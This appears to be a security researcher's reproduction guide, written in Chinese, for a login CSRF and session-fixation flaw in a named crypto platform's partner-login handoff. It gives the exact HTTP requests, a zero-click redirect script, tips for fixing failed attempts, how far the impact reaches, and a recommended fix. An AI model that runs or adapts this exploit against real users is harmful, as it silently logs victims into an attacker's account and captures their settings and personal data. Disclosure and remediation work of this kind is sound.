# predyx partners 交接 token 登录 CSRF / 会话固定 复现手册

## 一句话
`GET https://partners.predyx.pro/api/auth/handoff?token=<T>` 无 `state`、无 `Origin`/`Referer` 校验，
凭一个 60 秒有效、jti 一次性的交接 token 就能把浏览器已有的 `predyx_session` **覆盖**为 token 主体
（`Max-Age=2592000`，30 天）。攻击者页面只需一次顶层导航即可零点击完成；受害者后续操作与 PII 全部落进攻击者账号。

## 前置条件
1. 攻击者自持任一 predyx 钱包账号（SIWE 可登录：`/api/auth/wallet/challenge` → `personal_sign` → `/api/auth/wallet/verify`）。
2. 交接 token 由 `GET https://app.predyx.pro/api/auth/handoff`（带攻击者会话）实时签发：TTL 60 s、`jti` 一次性、`aud=partners.predyx.pro`。
   **必须现取现用**，攻击页后端代为获取，不要预先批量生成。
3. 受害者使用默认第三方 Cookie 策略的现代浏览器（Chrome/Chromium 实测），有无 partners 会话均可。
4. 投递方式：**顶层导航**（`location.replace` / 链接点击 / 307 / `<meta refresh>`）。`img` / `iframe` / `fetch` 不成立。
5. 有 mitm/记录代理时 `curl --noproxy '*'`、requests `trust_env=False`，否则 307 与 Set-Cookie 可能被改写。

## 步骤

### 1) 攻击者登录拿会话
```
POST https://app.predyx.pro/api/auth/wallet/challenge
Content-Type: application/json
{"address":"<ATTACKER_WALLET>"}
→ {"nonce":"..."}

POST https://app.predyx.pro/api/auth/wallet/verify
Content-Type: application/json
{"address":"<ATTACKER_WALLET>","nonce":"<nonce>","signature":"<sig>"}
→ 200 + Set-Cookie: predyx_session=<attacker session>
```

### 2) 实时签发交接 token
```
GET https://app.predyx.pro/api/auth/handoff
Cookie: predyx_session=<attacker session>

HTTP/2 307
Location: https://partners.predyx.pro/api/auth/handoff?token=<T>
```
`<T>` 是 JWT，payload 形如 `{sub:<attacker user_id>, aud:"partners.predyx.pro", exp:now+60s, jti:"..."}`。

### 3) 投递（受害者侧，零点击）
攻击者可控页面：
```html
<script>
  location.replace('https://partners.predyx.pro/api/auth/handoff?token=<T>');
</script>
```
响应：
```
HTTP/2 307
Location: https://partners.predyx.pro/
Set-Cookie: predyx_session=<attacker payload>; Path=/; Expires=<+30d>; Max-Age=2592000; Secure; HttpOnly; SameSite=lax
Set-Cookie: predyx_user_id=; Max-Age=0; ...
```

### 4) 判据（两条都要）
- 上一步 307 的 `Set-Cookie` 中 `predyx_session` **不等于**受害者原值；
- 受害者浏览器 `GET /api/auth/me` 返回的 `user_id` / `walletAddress` 变成攻击者的：
```
GET https://partners.predyx.pro/api/auth/me
Cookie: predyx_session=<被覆盖后的 cookie>
→ 200 {"user_id":"<attacker user_id>","user":{"walletAddress":"<attacker wallet>",...}}
```
- 补充判据：重启浏览器后仍为攻击者身份（30 天持久化）。

### 5) 证明危害（受害者在自己"看起来正常"的页面里操作）
```
POST https://partners.predyx.pro/api/identity/trade-settings
Origin: https://partners.predyx.pro
Content-Type: application/json
{"language":"ru","trade_slippage_percent":"9.9","auto_redeem":true}
→ 200 {"id":"<attacker user_id>","language":"ru","trade_slippage_percent":"9.9",...}

POST https://partners.predyx.pro/api/partner-program/applications
Origin: https://partners.predyx.pro
Content-Type: application/json
{"contact":"<victim email>","telegramUrl":"https://t.me/<victim>","twitterUrl":"https://x.com/<victim>",
 "otherSocialUrl":"https://youtube.com/@<victim>","geography":"EU","comment":"<marker>",
 "screenshotLinks":"https://img.example/<victim>.png"}
→ 200 {"id":"...","userId":"<attacker user_id>","status":"new"}
```
攻击者用自己的会话 `GET /api/auth/me`（partners 与 app 两个 host 均可）回读 `language` / `trade_slippage_percent`
即证明受害者配置写进攻击者账号；伙伴申请响应的 `userId` 直接回显攻击者 id，说明受害者 PII 落入攻击者名下。
对照组：受害者自己账号的这些字段仍是原值（如 `en` / `4.5`）。

## 失败时的常见原因（按出现频率）
1. **用 img/iframe/fetch 投递**：请求确实到达服务器、`jti` 被消费，但 Chrome 第三方 Cookie 策略拒绝落地 `Set-Cookie`，随后同一 token 重放是 307 无 `Set-Cookie`。看到"接口有响应但会话没变"就是这一条 → 改顶层导航。
2. **token 过期或已被消费**：TTL 仅 60 s、`jti` 一次性。每次投递前重新签发；调试时不要先手工 curl 一遍再用同一个 T。
3. **curl 没带 cookie jar**：`curl` 默认不保存 Set-Cookie，看不到"被覆盖"的现象 ≠ 不存在；用 `-c/-b` 或浏览器 devtools。
4. **Origin 不对**：写操作接口要求 `Origin: https://partners.predyx.pro`（缺/错会 403 CSRF_ORIGIN_REJECTED），这与 handoff 本身不校验 Origin 是两回事，别混用。
5. **代理/中间层**：记录代理会改写 307 或剥离 Set-Cookie → `--noproxy '*'`。
6. **拿 app.predyx.pro 的 token 直接打 partners 写接口**：会话域不同，按 `/api/auth/me` 确认当前身份再操作。

## 影响边界（如实记录，避免夸大）
- 已闭环：受害者浏览器被静默切换为攻击者身份 30 天；受害者后续的**交易设置写入**、**伙伴计划申请 PII**（contact / telegram / twitter / other social / geography / comment / screenshotLinks）落入攻击者 user_id，且交易设置可由攻击者通过 `/api/auth/me` 回读。
- 未闭环：`POST /api/partners/payout-wallet`、`POST /api/partners/telegram` 需已审批 partner 角色（非 partner 账号返回 `404 partner_not_found`）；`GET /api/partners/applications` 对非 partner 返回 404 空列表，故"受害者申请数据被攻击者读回"未验证。若受害者本身是 partner，资金类后果需另行验伤。
- 定性依据：partners 前端把该路径当登录入口，handoff 无 `state` 参数且服务端不校验 `Origin`/`Referer`，`jti` 不绑定浏览器 → 非设计内的跨站会话建立。

## 修复判据（守方视角，一句话）
handoff 必须要求 `state`/PKCE 且与发起会话绑定、校验 `Origin`/`Referer`、`SameSite=Strict`、或改为 POST + 一次性后端校验；
现有实现（GET + 不校验来源 + 直接覆盖 Cookie）三条全缺 → 可判 CSRF。